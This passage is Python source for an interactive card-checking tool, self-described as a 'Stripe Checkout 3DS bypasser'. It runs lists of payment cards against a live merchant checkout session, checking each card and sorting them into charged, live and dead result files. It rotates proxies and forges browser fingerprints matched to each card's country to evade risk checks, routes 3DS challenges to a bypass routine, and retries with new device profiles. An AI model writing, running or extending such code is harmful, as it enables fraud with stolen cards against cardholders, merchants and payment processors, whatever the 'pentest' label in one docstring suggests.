    if len(parts) == 4:  # user:pass:host:port
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    if len(parts) == 2:  # host:port
        return f"http://{parts[0]}:{parts[1]}"
    if "@" in raw:  # user:pass@host:port without a scheme
        return "http://" + raw
    return "http://" + raw


def read_lines(path: str) -> list[str]:
    with open(path, "r", encoding="utf-8") as f:
        return [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith("#")]


# ── Shared run state (safe across worker threads) ────────────────────────────

@dataclass
class RunState:
    url: str
    pk: str
    cs: str
    init: dict
    session: dict
    proxies: list
    proxy_idx: int = 0
    proxy_lock: threading.Lock = field(default_factory=threading.Lock)
    init_lock: threading.Lock = field(default_factory=threading.Lock)
    # serializes the confirm POST + checksum extraction across workers (Stripe
    # rotates init_checksum on every /confirm)
    confirm_lock: threading.Lock = field(default_factory=threading.Lock)
    stop: threading.Event = field(default_factory=threading.Event)


def pick_proxy(state: RunState) -> str | None:
    if not state.proxies:
        return None
    with state.proxy_lock:
        p = state.proxies[state.proxy_idx % len(state.proxies)]
        state.proxy_idx += 1
    return p


def apply_checksum(res: dict, state: RunState) -> None:
    nics = res.get("next_init_checksum")
    if nics:
        with state.init_lock:
            state.init["init_checksum"] = nics


def _init_snapshot(state: RunState) -> dict:
    """Copy the shared init under the lock (safe while other threads rotate the checksum)."""
    with state.init_lock:
        return dict(state.init)


def sleep_interruptible(secs: float, state: RunState) -> None:
    end = time.time() + secs
    while time.time() < end:
        if state.stop.is_set():
            return
        time.sleep(0.25)


# ── hCaptcha ─────────────────────────────────────────────────────────────────

def poll_captcha(state: RunState, hcap: dict, proxy: str | None, args) -> dict:
    """Wait for a human/solver to clear the hCaptcha, polling the PI status."""
    solve_url = make_solve_url(state.url, hcap)
    _note(f"hcaptcha required: {solve_url}", "ui.info")

    pk = hcap.get("pk", "")
    pi_id = hcap.get("pi_id", "")
    secret = hcap.get("pi_secret", "")
    cap_proxy = hcap.get("proxy") or proxy
    cap_fp = hcap.get("fp") or {}

    deadline = time.time() + args.captcha_wait
    last = {"status": "timeout", "msg": "Captcha poll timed out"}
    last_seen = time.time()

    while not state.stop.is_set():
        if time.time() >= deadline:
            break
        sleep_interruptible(min(5.0, max(0.1, deadline - time.time())), state)
        if state.stop.is_set() or time.time() >= deadline:
            break
        try:
            pr = poll_pi_status(pk, pi_id, secret, proxy=cap_proxy, fp=cap_fp)
        except Exception:
            pr = {"status": "unknown", "msg": "Poll error"}
        st = pr.get("status", "")
        if st not in ("waiting", "processing", "unknown", ""):
            last = pr
            last.setdefault("bypassed", False)
            break
        now = time.time()
        if now - last_seen >= 15:
            _note(f"waiting for captcha {_DOT} {int(deadline - now)}s left", "ui.info")
            last_seen = now

    last["solve_url"] = solve_url
    last.setdefault("bypassed", False)
    return last


# ── Per-card worker ──────────────────────────────────────────────────────────

# Outcomes a fresh confirm can plausibly flip (challenge vs. frictionless).
_CHALLENGE_MSGS = {"3DS Challenge Required", "3DS OTP Required"}


def process_card(card: str, state: RunState, args) -> dict:
    rec = {
        "card": card, "status": "dead", "msg": "", "bin": None,
        "time": 0.0, "bypassed": False, "proxy": None, "solve_url": None,
        "site_dead": False,
    }
    t0 = time.time()
    try:
        parsed = parse_card(card)
        if not parsed:
            rec["msg"] = "Invalid format"
            rec["time"] = round(time.time() - t0, 1)
            return rec

        cc = re.sub(r"\D", "", parsed["cc"])
        mm, yy, cvv = parsed["mm"], parsed["yy"], parsed["cvv"]

        proxy = pick_proxy(state)
        rec["proxy"] = proxy

        # BIN -> billing country (matches the bot's _co_bin_lookup_sync)
        # runs after pick_proxy so the lookup rides the card's proxy
        bin_cc = "US"
        if not args.no_bin:
            try:
                binfo = bin_lookup(cc[:6], proxy)
                rec["bin"] = binfo
                bin_cc = (binfo or {}).get("country_code") or "US"
            except Exception:
                pass

        # Fingerprint is built from the card's country so every request for this
        # card (PM, confirm, 3DS, polls) shares UA/lang/tz/screen/cookies.
        # Browser timezone/language follow the egress IP when it resolves (the
        # DS cross-checks them); billing still follows the BIN.
        egress_cc = _egress_country(proxy)
        fp = build_fingerprint(egress_cc or bin_cc, proxy)

        res = charge(cc, mm, yy, cvv, state.pk, state.cs, _init_snapshot(state), proxy, bin_cc, fp, confirm_lock=state.confirm_lock)
        apply_checksum(res, state)
        _dbg("card.confirm", card=cc[-4:], status=res.get("status"), msg=res.get("msg"),
             next_action=((res.get("3ds_data") or {}).get("pi_id")) if res.get("3ds_data") else None)

        # "Session Voided" -> re-grab the session on a fresh proxy, retry once.
        if res.get("msg") == "Session Voided":
            proxy = pick_proxy(state)
            rec["proxy"] = proxy
            egress_cc = _egress_country(proxy)
            fp = build_fingerprint(egress_cc or bin_cc, proxy)
            ns = grab_session(state.url, proxy, fp)
            if "error" not in ns:
                state.session = ns
                state.init = ns["init"]
                state.pk, state.cs = ns["pk"], ns["cs"]
                res = charge(cc, mm, yy, cvv, ns["pk"], ns["cs"], _init_snapshot(state), proxy, bin_cc, fp, confirm_lock=state.confirm_lock)
                apply_checksum(res, state)

        # 3DS -> bypasser
        if res.get("status") == "3ds" and res.get("3ds_data"):
            res = bypass_3ds_co(res["3ds_data"])
            apply_checksum(res, state)

            # A re-confirm on the SAME checkout session burns a fresh payatt
            # source but the DS has already seen this card on this session and
            # answers challenge_required/N — live-measured 2026-12-14: Y on the
            # first confirm of a fresh session, C on every subsequent confirm.
            # Default to 0 (no same-session retries); set STRIPE_AUTH_RETRIES
            # to re-enable when a flaky ACS front needs it.
            try:
                auth_retries = max(0, int(os.environ.get("STRIPE_AUTH_RETRIES", "0")))
            except ValueError:
                auth_retries = 0
            for retry in range(auth_retries):
                msg = str(res.get("msg", ""))
                fail_auth = ("failed authentication" in msg.lower()
                             or msg == "3DS Auth Failed")
                retryable = (res.get("status") == "error"
                             or msg in _CHALLENGE_MSGS or fail_auth)
                if not retryable:
                    break
                if res.get("status") == "error" and not (
                    "ACS Error" in msg or msg == "3DS Bypass Failed"
                ):
                    break
                if state.stop.is_set():
                    break
                if "no longer active" in msg.lower():
                    # Checkout session is burnt; further confirms 400 the same way.
                    _dbg("card.session_dead", card=cc[-4:])
                    rec["site_dead"] = True
                    break
                time.sleep(random.uniform(2.0, 4.0) * (retry + 1))
                proxy = pick_proxy(state)
                rec["proxy"] = proxy
                # New device profile: a rotated fingerprint is a different
                # browser as far as the ACS/risk engine is concerned.
                egress_cc = _egress_country(proxy)
                fp = build_fingerprint(egress_cc or bin_cc, proxy)
                res = charge(cc, mm, yy, cvv, state.pk, state.cs, _init_snapshot(state), proxy, bin_cc, fp, confirm_lock=state.confirm_lock)
                apply_checksum(res, state)
                if res.get("status") == "3ds" and res.get("3ds_data"):
                    res = bypass_3ds_co(res["3ds_data"])
                    apply_checksum(res, state)

        # 3DS OTP handoff: a human completes challenge_*.html (passcode entry),
        # the ACS posts the CRes to Stripe's hook, the source turns chargeable
        # and the PI polls through — keep polling until the window closes.
        if res.get("otp_poll") and not args.no_captcha_poll:
            op = res["otp_poll"]
            _note("3ds otp challenge — open the challenge file in a browser, "
                  "enter the passcode; polling", "ui.warn")
            deadline = time.time() + args.captcha_wait
            last_seen = time.time()
            while not state.stop.is_set() and time.time() < deadline:
                sleep_interruptible(min(5.0, max(0.1, deadline - time.time())), state)
                if state.stop.is_set() or time.time() >= deadline:
                    break
                try:
                    pr = poll_pi_status(op["pk"], op["pi_id"], op["secret"], proxy=proxy)
                except Exception:
                    pr = {"status": "unknown", "msg": "Poll error"}
                st = pr.get("status", "")
                if st not in ("waiting", "processing", "unknown", "", "requires_action"):
                    res = dict(pr)
                    res.setdefault("bypassed", True)
                    break
                now = time.time()
                if now - last_seen >= 15:
                    _note(f"waiting for otp entry {_DOT} {int(deadline - now)}s left", "ui.warn")
                    last_seen = now

        # hCaptcha -> poll (or just hand back the solve URL)
        if res.get("hcaptcha"):
            hcap = dict(res.get("hcaptcha_data", {}))
            if args.no_captcha_poll:
                res = {
                    "status": "captcha",
                    "msg": "hCaptcha required (not polling)",
                    "solve_url": make_solve_url(state.url, hcap),
                    "bypassed": False,
                }
            else:
                res = poll_captcha(state, hcap, proxy, args)
                res.setdefault("bypassed", False)

        # Normalize to the CLI's status vocabulary
        st = res.get("status", "dead")
        if st in ("waiting", "processing", "unknown", ""):
            st = "timeout"
        if st == "site_dead":
            st = "dead"
            rec["site_dead"] = True

        rec["status"] = st
        rec["msg"] = str(res.get("msg", ""))
        rec["bypassed"] = bool(res.get("bypassed"))
        rec["solve_url"] = res.get("solve_url")
        rec["challenge_file"] = res.get("challenge_file")
    except Exception as e:  # keep the batch alive
        rec["status"] = "error"
        rec["msg"] = f"Exception: {e}"
    rec["time"] = round(time.time() - t0, 1)
    return rec


# ── Display ──────────────────────────────────────────────────────────────────

def bin_line(info) -> str:
    if not isinstance(info, dict):
        return ""
    brand = info.get("brand") or info.get("scheme", "UNKNOWN")
    ctype = info.get("type", "UNKNOWN")
    bank = info.get("bank", "Unknown")
    country = info.get("country", "Unknown")
    return f"{brand} {ctype} {_DOT} {bank} {_DOT} {country}"


def print_result(rec: dict, args) -> None:
    """One card, one line — the live stream."""
    st = rec.get("status", "dead")
    # Quiet mode: only surface hits + captcha solves.
    if args.quiet and st not in ("charge", "live", "captcha"):
        if rec.get("solve_url"):
            _note(f"captcha solve: {rec['solve_url']}", "ui.info")
        return
    style = _status_style(rec)
    mark = _RING if st == "timeout" else _BULLET
    card = _mask_card(rec.get("card", ""))
    label = _bypass_label(rec)
    msg = str(rec.get("msg", ""))[:70]
    secs = f"{rec.get('time', 0)}s"
    if HAVE_RICH:
        _emit(f"  [{style}]{mark}[/{style}]"
              f" [ui.value]{_escape(card)}[/ui.value]"
              f"  [{style}]{_escape(label)}[/{style}]"
              f"  [ui.muted]{_escape(msg)}[/ui.muted]"
              f"  [ui.faint]{_escape(secs)}[/ui.faint]"
              + (f"  [ui.faint]via {_escape(_mask_proxy(rec['proxy']))}[/ui.faint]"
                 if rec.get("proxy") else ""))
    else:
        print(f"  {mark} {card}  {label}  {msg}  {secs}"
              + (f"  via {_mask_proxy(rec['proxy'])}" if rec.get("proxy") else ""))
    if rec.get("challenge_file"):
        _note(f"otp challenge page: {rec['challenge_file']} "
              f"(open in a browser, enter the passcode)", "ui.warn")
    if rec.get("solve_url"):
        _note(f"captcha solve: {rec['solve_url']}", "ui.info")


def print_summary(results: list, session: dict, written: list) -> None:
    charged = sum(1 for r in results if r["status"] == "charge")
    live = sum(1 for r in results if r["status"] == "live")
    dead = sum(1 for r in results if r["status"] in ("dead", "timeout"))
    error = sum(1 for r in results if r["status"] == "error")
    captcha = sum(1 for r in results if r["status"] == "captcha")
    total = len(results)
    amt = _format_amount(session.get("amount"), session.get("currency", "USD"))

    if not HAVE_RICH:
        print()
        print(f"merchant: {session.get('merchant', '?')}   amount: {amt}")
        print(f"total: {total}   charged: {charged}   live: {live}   "
              f"declined: {dead}   error: {error}   captcha: {captcha}")
        for r in results:
            print(f"  {r['card']}   {_bypass_label(r)}   {r['msg'][:60]}   [{r['time']}s]")
        for path, n in written:
            print(f"  wrote {path} ({n})")
        return

    _emit("")
    if total:
        # Fixed geometry so the table lines up with the hairlines above it:
        # CARD/STATUS/TIME are fixed, RESPONSE takes the rest, BIN only earns
        # a column on a wide terminal.
        width = console.width if HAVE_RICH else 80
        avail = width - 4
        n_cols = 5 if width >= 96 else 4
        fixed = 19 + 19 + 6          # card, status, time
        rest = max(16, avail - 2 * n_cols - fixed)
        bin_w = min(24, rest // 2) if n_cols == 5 else 0
        resp_w = rest - bin_w
        t = Table(box=_rbox.SIMPLE_HEAD, header_style="ui.head", show_edge=False,
                  pad_edge=False, padding=(0, 1))
        t.add_column("CARD", width=19, no_wrap=True)
        t.add_column("STATUS", width=19, no_wrap=True)
        t.add_column("RESPONSE", width=resp_w, no_wrap=True, overflow="ellipsis")
        if bin_w:
            t.add_column("BIN", width=bin_w, no_wrap=True, overflow="ellipsis")
        t.add_column("TIME", width=6, justify="right", no_wrap=True)
        for r in results[-80:]:
            stl = _status_style(r)
            row = [
                _escape(_pan(r["card"]) or r["card"]),
                f"[{stl}]{_escape(_bypass_label(r))}[/{stl}]",
                _escape(str(r["msg"])[:60]),
            ]
            if bin_w:
                row.append(_escape(bin_line(r["bin"])))
            row.append(f"{r['time']}s")
            t.add_row(*row)
        console.print(Padding(t, (0, 2)))

    # Stat row — only the non-zero counters carry colour.
    _emit("")
    stats = []
    for label, n, style in (("charged", charged, "ui.ok"), ("live", live, "ui.warn"),
                            ("declined", dead, "ui.bad"), ("error", error, "ui.bad"),
                            ("captcha", captcha, "ui.info")):
        stats.append(f"[{style}]{n} {label}[/{style}]" if n
                     else f"[ui.faint]0 {label}[/ui.faint]")
    _emit("  " + f"  {_DOT}  ".join(stats)
          + f"   [ui.faint]{_DOT} {total} total[/ui.faint]")
    for path, n in written:
        _emit(f"  [ui.faint]{_escape(path)} ({n})[/ui.faint]")


def _format_amount(amount_minor, currency) -> str:
    try:
        amt = int(amount_minor) / 100
    except (ValueError, TypeError):
        return f"{amount_minor} {currency}"
    sym = "$" if currency == "USD" else ""
    return f"{sym}{amt:.2f} {currency}"


# ── Result files ─────────────────────────────────────────────────────────────

def write_results(results: list, out_dir: str) -> list:
    groups = {"charged": [], "live": [], "dead": [], "errors": [], "captcha": []}
    for r in results:
        st = r["status"]
        if st == "charge":
            groups["charged"].append(r["card"])
        elif st == "live":
            groups["live"].append(r["card"])
        elif st in ("dead", "timeout"):
            groups["dead"].append(r["card"])
        elif st == "error":
            groups["errors"].append(r["card"])
        elif st == "captcha":
            groups["captcha"].append(r["card"])

    os.makedirs(out_dir, exist_ok=True)
    written = []
    for name, cards in groups.items():
        if not cards:
            continue
        path = os.path.join(out_dir, f"{name}.txt")
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(cards) + "\n")
        written.append((path, len(cards)))
    return written


# ── Orchestrator ─────────────────────────────────────────────────────────────

def run(url: str, cards: list, proxies: list, args) -> int:
    proxy0 = proxies[0] if proxies else None
    log(f"  grabbing session {_DOT} {'via proxy' if proxy0 else 'direct'} ...", "dim")
    fp0 = build_fingerprint("US", proxy0)
    try:
        with cf.ThreadPoolExecutor(max_workers=1) as ex:
            session = ex.submit(grab_session, url, proxy0, fp0).result(timeout=args.timeout)
    except cf.TimeoutError:
        log("  session grab timed out", "bad")
        return 1
    if not isinstance(session, dict) or "error" in session:
        log(f"  session error {_DOT} {(session or {}).get('error', 'unknown')}", "bad")
        _dbg("run.session_error", error=(session or {}).get("error"))
        return 1
    _dbg("run.session", merchant=session.get("merchant"), amount=session.get("amount"),
         currency=session.get("currency"), cards=len(cards), proxies=len(proxies))

    ui_session(session, args.workers, proxies)
    _rule()

    if not cards:
        _note("no cards given — session parsed only", "ui.warn")
        return 0

    if len(cards) > 1 and not proxies:
        _note("no proxy given — multiple cards will share one IP", "ui.warn")

    state = RunState(
        url=url, pk=session["pk"], cs=session["cs"],
        init=session["init"], session=session, proxies=proxies,
    )
    total = len(cards)
    log(f"  checking {total} card(s) {_DOT} {args.workers} worker(s)", "accent")

    results: list = []
    res_lock = threading.Lock()
    t_start = time.time()

    def _drain(futs: dict) -> None:
        for p in futs:
            p.cancel()
        state.stop.set()

    try:
        with cf.ThreadPoolExecutor(max_workers=max(1, args.workers)) as ex:
            futs = {ex.submit(process_card, c, state, args): c for c in cards}
            for fut in cf.as_completed(futs):
                if args.total_timeout and (time.time() - t_start) > args.total_timeout:
                    log(f"  total timeout ({args.total_timeout}s) — stopping", "warn")
                    _drain(futs)
                    break
                card = futs[fut]
                try:
                    rec = fut.result()
                except Exception as e:
                    rec = {"card": card, "status": "error", "msg": f"Exception: {e}",
                           "bin": None, "time": 0.0, "bypassed": False}
                with res_lock:
                    results.append(rec)
                _dbg("run.card", card=rec.get("card", "")[-20:], status=rec.get("status"),
                     msg=rec.get("msg"), bypassed=rec.get("bypassed"), time=rec.get("time"))
                print_result(rec, args)
                if rec.get("site_dead"):
                    log(f"  site dead {_DOT} {rec['msg']} — stopping", "bad")
                    _drain(futs)
                    break
    except KeyboardInterrupt:
        log("  interrupted — finishing in-flight cards", "warn")
        state.stop.set()

    written = [] if args.no_write else write_results(results, args.out)
    _dbg("run.done", total=len(results), secs=round(time.time() - t_start, 1),
         written=len(written))
    print_summary(results, state.session, written)
    return 0


# ── Interactive prompts ──────────────────────────────────────────────────────

DEFAULT_OUT = "results"


def _ask(prompt: str) -> str:
    """One minimal prompt: muted label, accent caret, silent answer."""
    label = prompt.strip()
    if label:
        _dbg("ask.prompt", prompt=label)
    if HAVE_RICH:
        head = f"  [ui.muted]{_escape(label)}[/ui.muted]" if label else "  "
        val = console.input(f"{head} [ui.accent]{_ARROW}[/ui.accent] ")
    else:
        val = input(f"  {label}: " if label else "  > ")
    val = (val or "").strip()
    if label:
        _dbg("ask.answer", value=val[:80])
    return val


# input() is process-global; workers asking for an OTP must serialize.
_STDIN_LOCK = threading.Lock()


def _prompt_otp(pi_id: str, retry: bool = False) -> str:
    """Ask the operator for the ACS passcode. Blank when non-interactive."""
    try:
        if not sys.stdin or not sys.stdin.isatty():
            return ""
    except Exception:
        return ""
    label = (f"3ds passcode rejected — retry {pi_id} (blank = hand off)" if retry
             else f"3ds passcode {pi_id} (blank = hand off)")
    with _STDIN_LOCK:
        try:
            val = _ask(label)
        except Exception:
            _dbg("otp.prompt_error", pi=pi_id, retry=retry)
            return ""
    val = re.sub(r"\s+", "", val)
    _dbg("otp.prompt", pi=pi_id, retry=retry, value=val, tty=True)
    return val


def _prompt_cards() -> list[str]:
    raw = _ask("cards (file, csv, or paste)")
    if raw:
        if os.path.isfile(raw):
            return read_lines(raw)
        return [c.strip() for c in re.split(r"[,\n]+", raw) if c.strip()]
    _note("paste cards, one per line — empty line to finish", "ui.faint")
    cards = []
    while True:
        line = _ask("")
        if not line:
            break
        cards.append(line)
    return cards


def _prompt_proxies() -> list[str]:
    raw = _ask("proxy (optional)")
    if not raw:
        return []
    if os.path.isfile(raw):
        out = []
        for x in read_lines(raw):
            p = normalize_proxy(x)
            if p:
                out.append(p)
        return out
    p = normalize_proxy(raw)
    return [p] if p else []


def _interactive():
    """Collect url/cards/proxies/options from stdin. Returns (url, cards, proxies, args) or None."""
    url = ""
    while True:
        url = _ask("checkout url")
        if not url:
            return None
        if "cs_live" in url or "checkout.stripe.com" in url:
            break
        log("  need cs_live_... or checkout.stripe.com/...", "bad")

    cards = _prompt_cards()
    if not cards:
        _note("no cards entered — session parsed only", "ui.warn")
    proxies = _prompt_proxies()

    # Everything else is automatic — no option prompts. Workers scale with the
    # proxy pool (one IP per card avoids confirm-checksum pileups and shared-IP
    # velocity flags); a single proxy means serial, one card at a time.
    workers = min(4, len(proxies)) if proxies else 1
    args = types.SimpleNamespace(
        no_bin=False,            # BIN lookup on — billing country always derived
        no_captcha_poll=False,   # always poll for an hCaptcha solve
        captcha_wait=180,        # 3-minute window for a human/solver
        quiet=False,
        timeout=140.0,
        total_timeout=0,         # no whole-run cap
        workers=max(1, workers),
        no_write=False,
        out=DEFAULT_OUT,
    )
    log(f"  auto {_DOT} {args.workers} worker(s) {_DOT} captcha wait "
        f"{args.captcha_wait}s {_DOT} bin lookup on {_DOT} ./{DEFAULT_OUT}/", "dim")
    return url, cards, proxies, args


def _dump(name: str, text: str) -> None:
    """Write a raw step artifact when STRIPE_DUMP=1 (offline pentest material).

    Files land in `3ds_dump/` and are numbered so a full chain run is replayable
    in order without the debug log's 160-char elision.
    """
    if not _DUMP:
        return
    with _DBG_LOCK:
        try:
            os.makedirs(_DUMP_DIR, exist_ok=True)
            _DUMP_N[0] += 1
            safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", name)[:60] or "step"
            with open(os.path.join(_DUMP_DIR, f"{_DUMP_N[0]:03d}_{safe}"), "w",
                      encoding="utf-8") as f:
                f.write(text or "")
        except Exception:
            pass


def _dbg(step: str, **fields) -> None:
    """Trace one flow step — to `3ds_debug.log` and the console when enabled.

    Enabled by `-d` (or STRIPE_DEBUG=1 / STRIPE_LOG_LEVEL=DEBUG). Values are
    repr'd and elided when None; long blobs are cut at 160 chars. The log file
    keeps the plain `HH:MM:SS step k=v` shape so it stays grep-friendly.
    """
    if not _DEBUG:
        return
    parts = []
    for k, v in fields.items():
        if v is None or v == "":
            continue
        s = repr(v)
        parts.append(f"{k}={s if len(s) <= 160 else s[:157] + '...'}")
    ts = time.strftime("%H:%M:%S")
    kv = " ".join(parts)
    line = f"{ts} {step} {kv}".rstrip()
    with _DBG_LOCK:
        try:
            with open(_DEBUG_LOG, "a", encoding="utf-8") as f:
                f.write(line.rstrip() + "\n")
        except Exception:
            pass
    try:
        if HAVE_RICH:
            _emit(f"  [ui.faint]{ts}[/ui.faint] [ui.muted]{_escape(step)}[/ui.muted]"
                  f" [ui.faint]{_escape(kv)}[/ui.faint]")
        else:
            print(f"  {line}")
    except Exception:
        print(line, file=sys.stderr)


# ── CLI ──────────────────────────────────────────────────────────────────────

_USAGE = """usage: co.py [-d] [-h]

Stripe Checkout CLI - 3DS bypasser.

  -d, --debug   trace every step of the flow to 3ds_debug.log
  -h, --help    show this help

Prompts: checkout url, cards, proxy. Everything else is automatic.
"""


def _parse_args(argv: list) -> tuple:
    """Minimal flag parsing: -d/--debug turns the trace on, -h prints usage."""
    debug = False
    for a in argv:
        if a in ("-d", "--debug"):
            debug = True
        elif a in ("-h", "--help"):
            return debug, "help"
        elif a.startswith("-"):
            return debug, f"unknown option {a} (try -h)"
    return debug, ""


def main() -> int:
    global _DEBUG

    debug, arg_err = _parse_args(sys.argv[1:])
    if arg_err == "help":
        print(_USAGE)
        return 0
    if arg_err:
        print(arg_err, file=sys.stderr)
        return 2
    if debug:
        _DEBUG = True

    # Configure the root logger only if nothing else already has (avoids
    # duplicate handlers when embedded) — without a handler the engine's
    # logger.warning(...) calls are invisible.
    if not logging.getLogger().handlers:
        logging.basicConfig(
            level=os.environ.get("STRIPE_LOG_LEVEL", "WARNING").upper(),
            format="%(levelname)s %(message)s",
        )
    if _DEBUG:
        logging.getLogger().setLevel(logging.DEBUG)

    ui_banner(trace=os.path.basename(_DEBUG_LOG) if _DEBUG else "")
    _dbg("run.start", debug_log=os.path.abspath(_DEBUG_LOG), argv=sys.argv[1:])

    try:
        got = _interactive()
    except (KeyboardInterrupt, EOFError):
        print("\n  aborted", file=sys.stderr)
        return 130
    if not got:
        return 2
    url, cards, proxies, args = got

    seen = set()
    cards = [c for c in cards if not (c in seen or seen.add(c))]

    try:
        return run(url, cards, proxies, args)
    except KeyboardInterrupt:
        print("\n  interrupted", file=sys.stderr)
        return 130


if __name__ == "__main__":
    raise SystemExit(main())
